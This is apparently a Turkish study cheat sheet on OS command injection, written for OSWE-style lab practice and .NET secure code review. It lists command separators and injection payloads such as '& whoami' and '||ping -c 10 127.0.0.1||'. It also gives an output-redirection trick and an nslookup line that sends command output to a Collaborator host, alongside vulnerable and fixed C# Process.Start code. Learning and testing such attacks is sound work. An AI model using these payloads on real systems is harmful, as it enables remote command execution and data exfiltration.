# OS Command Injection Cheat Sheet (OSWE odaklı + .NET secure code review)

> **Kural:** Uygulama kullanıcı input'unu bir shell komutuna gömüyorsa → ayırıcılarla ikinci komut çalıştır. Çıktı dönmüyorsa (blind) → time delay veya OAST ile kanıtla (SQLi/SSRF blind refleksinin aynısı).

---

## 0. Tanım
Uygulama bir OS shell komutu çalıştırırken içine kullanıcı verisi koyuyor. Saldırgan ayırıcı karakterle **ikinci bir komut** enjekte eder → sunucuda komut çalıştırır (RCE).

Örnek: `stockreport.sh 2 1` → storeId'ye `1 & whoami` → `stockreport.sh 2 1 & whoami`.

---

## 1. Komut ayırıcıları
| Ayırıcı | Ne yapar |
|---------|----------|
| `;` | Sırayla çalıştır (Unix) |
| `&` | Ayır, ikisi de çalışsın |
| `&&` | İlki başarılıysa ikinciyi çalıştır |
| `\|` | İlkinin çıktısını ikinciye pipe et |
| `\|\|` | İlki başarısızsa ikinciyi çalıştır |
| `` `cmd` `` / `$(cmd)` | Inline command substitution |
| `%0a` | Newline = yeni komut |

**URL-encode:** Ham `&` URL'de parametre ayırıcı → değer olarak ulaşsın diye **`%26`** yap. (Burp otomatik encode eder.)

**Wrapping:** `& cmd &` → ilk `&` orijinalden ayırır, ikinci `&` kalanı güvene alır. `|| cmd ||` da yaygın.

---

## 2. Simple case (çıktı dönüyor)
Input'a ayırıcı + komut ekle, çıktı cevapta görünür:
```
storeId=1 & whoami
```
> **Lab (simple case):** `productId=2&storeId=1%20%26%20whoami` → whoami çıktısı cevapta.

---

## 3. Blind (çıktı dönmüyor)
Aynı blind refleks: output yok → **time** veya **OAST** ile kanıtla.

### 3a. Time delays
```
& ping -c 10 127.0.0.1 &      # ~10 sn gecikme (Linux)
& sleep 10 &
|| ping -c 10 127.0.0.1 ||
```
Cevap 10 sn geç gelirse → komut çalıştı. (= blind SQLi `pg_sleep(10)` mantığı)

> **Lab (time delays):** feedback formunda zafiyetli alan **`email`** (message değil!). Her parametreyi teker teker dene. `email=||ping+-c+10+127.0.0.1||` → 10 sn delay.

### 3b. Output redirection
Çıktıyı web'den erişilebilir bir dosyaya yaz, sonra oku:
```
& whoami > /var/www/images/output.txt &
```
Sonra tarayıcıdan `/image?filename=output.txt` ile oku.

### 3c. OAST (Collaborator — data exfil)
DNS/HTTP ile çıktıyı dışarı sızdır (SQLi OAST'ın aynısı):
```
& nslookup `whoami`.COLLABORATOR-ID.oastify.com &
& nslookup $(whoami).COLLABORATOR-ID.oastify.com &
```
Collaborator'da gelen DNS alt-domain'inde komut çıktısını görürsün.

---

## 4. Faydalı komutlar
`whoami`, `id`, `uname -a`, `hostname`, `ifconfig`/`ip a`, `ls`, `cat /etc/passwd`, `ping`, `sleep`, `nslookup`, `curl`.

---

## 5. Zafiyetli alanı bulma
- İsteğin **tüm parametrelerini** dene (name, email, subject, message, header'lar).
- Simple'da çıktı ara; blind'de time delay ile tara.
- Zafiyetli alan beklenmedik olabilir (lab'da `email`'di).

---

## 6. .NET / secure code review (mülakat)

Tehlikeli — kullanıcı input'u shell komutuna gidiyor:
```csharp
// TEHLİKELİ
Process.Start("cmd.exe", "/c dir " + userInput);
Process.Start(new ProcessStartInfo("bash", $"-c \"report.sh {userInput}\""));
```

**Fix:**
- **Shell'i hiç kullanma** — `cmd.exe /c`, `bash -c`, `UseShellExecute=true`'dan kaçın
- Argümanları **dizi olarak** geç (concat yok): `ProcessStartInfo.ArgumentList.Add(userInput)` → OS argümanı ayrı alır, shell yorumlamaz
- Mümkünse OS komutu yerine **native API/kütüphane** kullan (dosya işlemi için `System.IO`, vb.)
- Input'u **allowlist** ile doğrula (beklenen format)

**Mülakat cümlesi:** *"Kullanıcı input'unu shell string'ine concat edince command injection olur. Fix: shell kullanmam, `ProcessStartInfo.ArgumentList` ile argümanları ayrı geçerim (concat yok), mümkünse OS komutu yerine native API. Blacklist karakter filtreleme kırılgan — allowlist + shell'siz çalıştırma."*

---

## 7. Metodoloji
1. OS komutu çalıştırabilecek özellik bul (stok kontrol, ping/traceroute aracı, dosya işleme, PDF/resim dönüştürme, feedback/mail)
2. Tüm parametreleri ayırıcı + `whoami` ile dene → çıktı dönüyor mu
3. Dönmüyorsa (blind) → time delay (`ping -c 10` / `sleep 10`) ile tara
4. Kanıtlandıysa → output redirection (dosyaya yaz-oku) veya OAST (Collaborator exfil)

---

## Çözülen lab'lar
- OS command injection, simple case (`& whoami`)
- Blind OS command injection with time delays (`email=||ping -c 10 127.0.0.1||`)

## Atlandı (aynı blind mantık, yapılmadı)
- Blind with output redirection
- Blind with out-of-band interaction (Collaborator)
- Blind with out-of-band data exfiltration